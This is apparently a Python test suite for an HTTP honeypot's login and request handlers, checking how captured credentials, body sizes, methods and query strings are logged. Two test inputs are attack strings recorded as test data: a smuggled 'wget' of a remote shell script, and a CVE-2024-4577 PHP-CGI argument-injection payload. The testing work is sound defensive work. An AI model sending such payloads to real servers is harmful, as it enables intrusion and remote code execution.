"""POST /login ハンドラ（HTTPHoneypot._handle_login）を実際に呼ぶテスト.

- spec 7 task 7.6: 非 form ボディ・接続エラー時のバッファ・基本フィールド
- spec 7.02 task 2.6（Property 5）: 1 MB 超の POST は 413 を返しイベントを発行しない
- spec 7.01: POST /login の body_preview に生ボディが入る

aiohttp の make_mocked_request でリクエストを組み立て、Redis には接続しない。
"""

import asyncio
from typing import Any
from unittest.mock import AsyncMock, MagicMock

import pytest
from aiohttp import web
from aiohttp.streams import StreamReader
from aiohttp.test_utils import make_mocked_request
from multidict import CIMultiDict

from honeywatch.collector.events import AttackEvent
from honeywatch.collector.handler import EventQueue
from honeywatch.honeypot.http import BODY_PREVIEW_LIMIT, MAX_BODY_SIZE, HTTPHoneypot

_REMOTE = "203.0.113.5"
_SOURCE_PORT = 44444


def _request(
    method: str,
    body: bytes | None = None,
    content_type: str = "application/x-www-form-urlencoded",
) -> web.Request:
    headers = CIMultiDict({"User-Agent": "pytest-agent"})
    payload: Any = None
    if body is not None:
        headers["Content-Type"] = content_type
        headers["Content-Length"] = str(len(body))
        payload = StreamReader(MagicMock(), limit=2**16, loop=asyncio.get_running_loop())
        payload.feed_data(body)
        payload.feed_eof()
    transport = MagicMock()
    transport.get_extra_info.return_value = (_REMOTE, _SOURCE_PORT)
    return make_mocked_request(
        method,
        "/login",
        headers=headers,
        payload=payload,
        transport=transport,
    )


def _honeypot(publish: AsyncMock | None = None) -> tuple[HTTPHoneypot, AsyncMock]:
    queue = MagicMock(spec=EventQueue)
    queue.publish = publish or AsyncMock(return_value="1-0")
    return HTTPHoneypot(queue), queue.publish


def _published(publish: AsyncMock) -> AttackEvent:
    publish.assert_awaited_once()
    event: AttackEvent = publish.await_args.args[0]
    return event


async def test_form_post_records_login_attempt_with_basic_fields() -> None:
    """基本フィールド（source_ip / source_port / destination_port / method / path）が入る."""
    honeypot, publish = _honeypot()
    body = b"email=victim%40example.com&password=hunter2"

    res = await honeypot._handle_login(_request("POST", body))

    assert res.status == 401
    event = _published(publish)
    assert event.event_type == "http_login_attempt"
    assert event.protocol == "http"
    assert event.source_ip == _REMOTE
    assert event.source_port == _SOURCE_PORT
    assert event.destination_port == honeypot._reported_port
    assert event.raw_data["method"] == "POST"
    assert event.raw_data["path"] == "/login"
    assert event.raw_data["email"] == "victim@example.com"
    assert event.raw_data["password"] == "hunter2"
    # spec 7.01: 生ボディも保持する
    assert event.raw_data["body_preview"] == body.decode()


async def test_json_post_extracts_credentials() -> None:
    """JSON で送られたログイン試行も email / password を構造化して記録する（D30）."""
    honeypot, publish = _honeypot()

    res = await honeypot._handle_login(
        _request("POST", b'{"email": "a@b.c", "password": "x"}', "application/json")
    )

    assert res.status == 401
    event = _published(publish)
    assert event.raw_data["email"] == "a@b.c"
    assert event.raw_data["password"] == "x"


@pytest.mark.parametrize(
    ("body", "content_type"),
    [
        (b"email=a%40b.c&password=x", "text/plain"),
        (b"\xff\xfe\x00binary", "application/octet-stream"),
        (b"", "application/x-www-form-urlencoded"),
    ],
)
async def test_non_form_body_stores_none_and_continues(body: bytes, content_type: str) -> None:
    """form として値を取り出せないボディでも email/password は None で、イベントは発行される."""
    honeypot, publish = _honeypot()

    res = await honeypot._handle_login(_request("POST", body, content_type))

    assert res.status == 401
    event = _published(publish)
    assert event.raw_data["email"] is None
    assert event.raw_data["password"] is None


async def test_connection_error_buffers_event() -> None:
    """publish が ConnectionError を送出したらメモリバッファに 1 件積まれる."""
    honeypot, publish = _honeypot(AsyncMock(side_effect=ConnectionError("redis down")))

    res = await honeypot._handle_login(_request("POST", b"email=a%40b.c&password=p"))

    assert res.status == 401
    assert len(honeypot._buffer) == 1
    assert honeypot._buffer[0].event_type == "http_login_attempt"


async def test_body_over_max_size_returns_413_without_event() -> None:
    """1 MB + 1 バイトの POST は 413 を返し、イベントを発行しない（spec 7.02 Property 5）."""
    honeypot, publish = _honeypot()
    body = b"email=" + b"a" * (MAX_BODY_SIZE + 1 - len(b"email="))
    assert len(body) == MAX_BODY_SIZE + 1

    res = await honeypot._handle_login(_request("POST", body))

    assert res.status == 413
    publish.assert_not_awaited()
    assert len(honeypot._buffer) == 0


async def test_body_at_max_size_is_accepted_and_preview_truncated() -> None:
    """ちょうど 1 MB は受け付け、body_preview は先頭 BODY_PREVIEW_LIMIT バイトになる."""
    honeypot, publish = _honeypot()
    body = b"email=" + b"a" * (MAX_BODY_SIZE - len(b"email="))

    res = await honeypot._handle_login(_request("POST", body))

    assert res.status == 401
    event = _published(publish)
    assert len(event.raw_data["body_preview"]) == BODY_PREVIEW_LIMIT


async def test_unsupported_method_is_recorded_and_returns_405() -> None:
    """GET / POST 以外は 405 を返しつつ、http_request イベントとして記録する（D32）."""
    honeypot, publish = _honeypot()

    res = await honeypot._handle_login(_request("PUT", b"probe=1", "text/plain"))

    assert res.status == 405
    event = _published(publish)
    assert event.event_type == "http_request"
    assert event.raw_data["method"] == "PUT"
    assert event.raw_data["path"] == "/login"
    assert event.raw_data["status_code"] == 405
    assert event.raw_data["body_preview"] == "probe=1"
    assert event.raw_data["email"] is None


async def test_unsupported_method_with_huge_body_is_recorded_without_preview() -> None:
    honeypot, publish = _honeypot()
    body = b"a" * (MAX_BODY_SIZE + 1)

    res = await honeypot._handle_login(_request("DELETE", body, "text/plain"))

    assert res.status == 405
    assert _published(publish).raw_data["body_preview"] is None


@pytest.mark.parametrize(
    ("path", "status"),
    [
        ("/api", 403),
        ("/api/", 403),
        ("/api/v1/users", 403),
        ("/api.php", 404),
        ("/apiary", 404),
        ("/apis/v1", 404),
    ],
)
def test_api_paths_are_matched_by_segment(path: str, status: int) -> None:
    """/api と /api/ 配下だけを API 扱い（403）にし、/api.php 等は 404 にする（D9）."""
    honeypot, _ = _honeypot()

    got_status, _body, _ctype = honeypot._determine_response("GET", path)

    assert got_status == status


# --- クエリ文字列の記録（修正 spec 7.03） ---


def _get(path_qs: str) -> web.Request:
    transport = MagicMock()
    transport.get_extra_info.return_value = (_REMOTE, _SOURCE_PORT)
    return make_mocked_request(
        "GET", path_qs, headers=CIMultiDict({"User-Agent": "pytest-agent"}), transport=transport
    )


async def test_query_string_is_recorded_as_sent() -> None:
    """`?` より後ろを、送られてきたまま（URL エンコード済み）で記録する."""
    honeypot, publish = _honeypot()

    await honeypot._handle_request(_get("/shell?cd+/tmp%3Bwget+http://203.0.113.9/x.sh"))

    event = _published(publish)
    assert event.raw_data["path"] == "/shell"
    assert event.raw_data["query"] == "cd+/tmp%3Bwget+http://203.0.113.9/x.sh"


async def test_query_keeps_raw_bytes_like_cve_2024_4577() -> None:
    """CVE-2024-4577 の `%AD`（ソフトハイフン）のような痕跡もそのまま残す."""
    honeypot, publish = _honeypot()

    await honeypot._handle_request(
        _get("/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input")
    )

    assert _published(publish).raw_data["query"].startswith("%ADd+allow_url_include%3d1")


async def test_no_query_is_recorded_as_none() -> None:
    honeypot, publish = _honeypot()

    await honeypot._handle_request(_get("/index.php"))

    assert _published(publish).raw_data["query"] is None


async def test_login_events_also_record_query() -> None:
    """/login の GET（フォーム表示）とメソッド不許可（405）でもクエリを記録する."""
    honeypot, publish = _honeypot()

    await honeypot._handle_login(_get("/login?redirect=%2Fadmin"))

    assert _published(publish).raw_data["query"] == "redirect=%2Fadmin"


async def test_login_post_records_query() -> None:
    honeypot, publish = _honeypot()
    transport = MagicMock()
    transport.get_extra_info.return_value = (_REMOTE, _SOURCE_PORT)
    body = b"email=a%40b.example&password=x"
    payload = StreamReader(MagicMock(), limit=2**16, loop=asyncio.get_running_loop())
    payload.feed_data(body)
    payload.feed_eof()
    request = make_mocked_request(
        "POST",
        "/login?next=%2Fdashboard",
        headers=CIMultiDict(
            {
                "Content-Type": "application/x-www-form-urlencoded",
                "Content-Length": str(len(body)),
            }
        ),
        payload=payload,
        transport=transport,
    )

    res = await honeypot._handle_login(request)

    assert res.status == 401
    event = _published(publish)
    assert event.event_type == "http_login_attempt"
    assert event.raw_data["query"] == "next=%2Fdashboard"
